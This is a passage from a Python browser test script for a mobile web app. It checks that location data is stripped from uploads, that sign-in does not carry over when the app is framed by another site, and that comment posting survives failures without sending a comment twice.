        new = sql("select media_path,poster_path from public.clips where user_id=(select id from public.profiles where username='test.me') order by created_at desc limit 1")[0]; raw = [urllib.request.urlopen(f'{F}/storage/v1/object/public/clips/{new[k]}').read() for k in ('media_path', 'poster_path')]; step(not dirty(raw[0]) and not dirty(raw[1]) and len(raw[0]) > 20000, f'picked, posted, fetched back from the server: {dirty(raw[0])} {dirty(raw[1])}'); print(f'  a clip with GPS in it, posted through the app: {len(raw[0]) // 1024} KB on the server, place in it: nothing' if not dirty(raw[0]) else '')
        step(js("return navigator.serviceWorker.getRegistration().then(r=>!!(r&&(r.active||r.installing||r.waiting)))"), 'the service worker is in'); g.evaluate("localStorage.setItem('probe','1')"); step(not bad, f'console: {bad[:3]}'); judge('chromium', js, len(ROUTES) + 12)
        off = next(x for f in glob.glob('/proc/[0-9]*/cmdline') for x in [z for z in open(f, errors='ignore').read().split('\0')] if x.startswith('--disable-features=') and 'ThirdPartyStoragePartitioning' in x); b.close() # Playwright switches off what every Chrome since 115 has on: a site in a frame gets storage of its own
        b = p.chromium.launch(ignore_default_args=[off], args=[off.replace('ThirdPartyStoragePartitioning,', '').replace(',ThirdPartyStoragePartitioning', '')]); c = b.new_context(); g = c.new_page(); g.goto(U + '/about'); g.evaluate("localStorage.setItem('probe','1')"); f = c.new_page(); f.goto(f'http://127.0.0.1:{q2}/frame.html'); f.wait_for_timeout(1500); step(f.frames[1].evaluate("localStorage.getItem('probe')") is None, 'in a frame on another site the app is signed out: nothing to steal a tap for (chromium)'); b.close()
    from wk import WK
    w = WK(390, 844); w.go(U + '/', 3); sess = json.loads(http_('POST', '/auth/v1/token?grant_type=password', {'email': 'testme@example.com', 'password': 'password1'})[1])
    for r in ROUTES[:12]: w.go(U + r.replace('#', '?x#'), 1.2)
    w.js("localStorage.setItem('scrollbite-auth', arguments[0]); localStorage.setItem('probe','1')", json.dumps({**sess, 'expires_at': int(time.time()) + 3600}))
    for r in ROUTES: w.go(U + r.replace('#', '?x#'), 1.3)
    w.go(U + '/map', 2.5); step(w.js("return [...document.querySelectorAll('canvas')].some(c=>c.width>100)"), 'the map draws in WebKit'); w.go(U + '/', 3); step(w.js("return [...document.querySelectorAll('video')].some(v=>v.videoWidth>0)") or not w.js("return document.querySelectorAll('video').length"), 'a clip from the server is there in WebKit'); print('  webkit signed in:', w.js("return !!localStorage.getItem('scrollbite-auth')")); judge('webkit', w.js, len(ROUTES) + 14)
    w.go(f'http://127.0.0.1:{q2}/frame.html', 3); w.rq('POST', w.s + '/frame', {'id': 0}); step(w.js("return localStorage.getItem('probe')") is None, 'in a frame on another site the app is signed out (webkit)'); w.quit(); srv.shutdown(); web.shutdown()

@part
def comment(_): # needs the patch to sheets/Comments.jsx (plan2/lock-comments.patch) and the page of up.sh
    if 'db/comments' not in open(f'{ROOT}/src/sheets/Comments.jsx').read(): print('  NOT TESTED: src/sheets/Comments.jsx does not use db/comments.js yet (plan2/lock-comments.patch)'); return
    from playwright.sync_api import sync_playwright
    http('POST', '/__reset', {'scene': 'full'}); rows = lambda: [r['body'] for r in sql("select body from public.comments where body like 'Mark %' order by created_at")]
    with sync_playwright() as p:
        b = p.chromium.launch(); c = b.new_context(viewport={'width': 390, 'height': 844}, has_touch=True, is_mobile=True, reduced_motion='reduce', service_workers='block'); g = c.new_page(); g.set_default_timeout(9000); g.goto(BASE + '/signin'); g.get_by_label('Email').fill('testme@example.com'); g.get_by_label('Password').fill('password1'); g.get_by_role('button', name='Sign in', exact=True).click(); g.wait_for_function("!/signin/.test(location.pathname)"); g.wait_for_timeout(1500)
        def sheet():
            g.goto(BASE + '/place/node-101'); g.get_by_test_id('clip-grid').get_by_role('button').first.click(); g.wait_for_timeout(400); g.get_by_role('button', name=re.compile('^Comments')).first.click(); g.get_by_label('Write a comment').wait_for(); g.wait_for_timeout(500)
        say = lambda t: (g.get_by_label('Write a comment').fill(t), g.get_by_role('button', name='Post comment').click()); again = g.get_by_role('button', name='Not sent. Try again')
        def until(f, n=40):
            for _ in range(n):
                if f(): return True
                g.wait_for_timeout(150)
            return False
        # 1. it never reached the server: closed, app reloaded, still there, one tap sends it
        sheet(); http('POST', '/__fail', {'match': 'POST /rest/v1/comments', 'times': 1}); say('Mark one'); again.wait_for(); g.keyboard.press('Escape'); g.wait_for_timeout(500); g.reload(); g.wait_for_timeout(2000); sheet(); step(again.count() == 1 and rows() == [], f'a comment that failed is still there after closing the app: {again.count()}, {rows()}'); again.click(); step(until(lambda: rows() == ['Mark one']) and until(lambda: again.count() == 0), f'and goes out with one tap: {rows()}')
        # 2. it did reach the server, only the answer got lost: a second try is not a second comment
        g.evaluate("(()=>{const f=window.fetch;let n=1;window.fetch=async(u,o)=>{const r=await f(u,o);if(n&&/rest.v1.comments/.test(String(u?.url||u))&&(o?.method||u?.method)==='POST'){n=0;throw new TypeError('Failed to fetch')}return r}})()"); say('Mark two'); again.wait_for(); step(rows() == ['Mark one', 'Mark two'], f'it is on the server: {rows()}'); again.click(); step(until(lambda: again.count() == 0), 'the second try is fine'); g.wait_for_timeout(600); step(rows() == ['Mark one', 'Mark two'], f'and still one comment: {rows()}'); step(g.get_by_text('Mark two', exact=True).count() == 1, 'and one on the screen')
        # 3. thrown away, and gone at sign out
        http('POST', '/__fail', {'match': 'POST /rest/v1/comments', 'times': 1}); say('Mark three'); again.wait_for(); step(g.evaluate("!!localStorage.getItem('sb-draft-comments')"), 'kept on the phone'); g.locator('li').filter(has=again).get_by_role('button', name='Delete', exact=True).click(); step(g.evaluate("localStorage.getItem('sb-draft-comments')") is None and again.count() == 0, 'thrown away by hand'); b.close()


if __name__ == '__main__':
    assert F.startswith('http://localhost:'); need = [k for k in PART if (not only or k in only)]
    for k in need: print(k); PART[k](None)
    print(f'{n[0]} checks, {len(fails)} failed'); sys.exit(bool(fails))
